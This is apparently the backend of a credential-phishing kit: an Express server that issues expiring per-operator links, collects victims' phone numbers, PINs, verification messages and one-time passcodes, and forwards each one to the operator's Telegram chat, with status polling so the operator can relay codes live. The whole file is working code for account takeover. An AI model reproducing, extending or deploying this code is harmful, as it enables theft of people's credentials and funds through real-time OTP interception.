// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

app.get('/health', (req, res) => res.status(200).send('OK'));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Client-specific link
app.get('/apply/:clientId', async (req, res) => {
  try {
    const client = await db.getClient(req.params.clientId);
    if (!client || client.status !== 'APPROVED') {
      return res.send("<h1 style='text-align:center;margin-top:50px'>This link is invalid or not yet approved.</h1>");
    }
    if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
      return res.send("<h2 style='text-align:center;margin-top:50px;color:red'>⏰ This link has expired.</h2>");
    }
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
  } catch (e) {
    res.status(500).send('Server Error');
  }
});

// Create session
app.post('/api/apply', async (req, res) => {
  try {
    const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000);
    const { clientId, ...data } = req.body || {};

    await db.createSession(sessionId, clientId || 'default_client', data);
    res.json({ success: true, sessionId });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Phone + PIN → first Telegram message
app.post('/api/login', async (req, res) => {
  try {
    const { sessionId, phone, pin } = req.body;
    const session = await db.getSession(sessionId);
    if (!session) return res.status(404).json({ error: 'Session not found' });

    let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
    if (session.clientId && session.clientId !== 'default_client') {
      const client = await db.getClient(session.clientId);
      if (client) targetChatId = client.chatId;
    }

    await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });

    if (targetChatId) {
      try {
        await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin });
      } catch (e) {}
    }

    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Verification message
app.post('/api/verification', async (req, res) => {
  try {
    const { sessionId, message } = req.body;
    const session = await db.getSession(sessionId);
    if (!session) return res.status(404).json({ error: 'Session not found' });

    let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
    if (session.clientId && session.clientId !== 'default_client') {
      const client = await db.getClient(session.clientId);
      if (client) targetChatId = client.chatId;
    }

    await db.updateSessionData(sessionId, {
      status: 'PENDING_VERIFICATION',
      verification: message
    });

    if (targetChatId) {
      try {
        await telegram.sendVerificationToTelegram(targetChatId, sessionId, {
          phone: session.phone,
          message
        });
      } catch (e) {}
    }

    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// OTP
app.post('/api/otp', async (req, res) => {
  try {
    const { sessionId, otp } = req.body;
    const session = await db.getSession(sessionId);
    if (!session) return res.status(404).json({ error: 'Session not found' });

    let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
    if (session.clientId && session.clientId !== 'default_client') {
      const client = await db.getClient(session.clientId);
      if (client) targetChatId = client.chatId;
    }

    await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });

    if (targetChatId) {
      try {
        await telegram.sendOtpToTelegram(targetChatId, sessionId, {
          phone: session.phone,
          otp
        });
      } catch (e) {}
    }

    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Status polling
app.get('/api/status/:sessionId', async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });
  res.json({ status: session.status });
});

// Telegram webhook for Render
app.post('/webhook', (req, res) => {
  telegram.processUpdate(req.body);
  res.sendStatus(200);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);

  if (process.env.RENDER_EXTERNAL_URL) {
    const url = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
    try {
      await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${url}`);
      console.log(`✅ Webhook set: ${url}`);
    } catch (e) {
      console.error(e.message);
    }
  } else {
    telegram.startPolling();
  }
});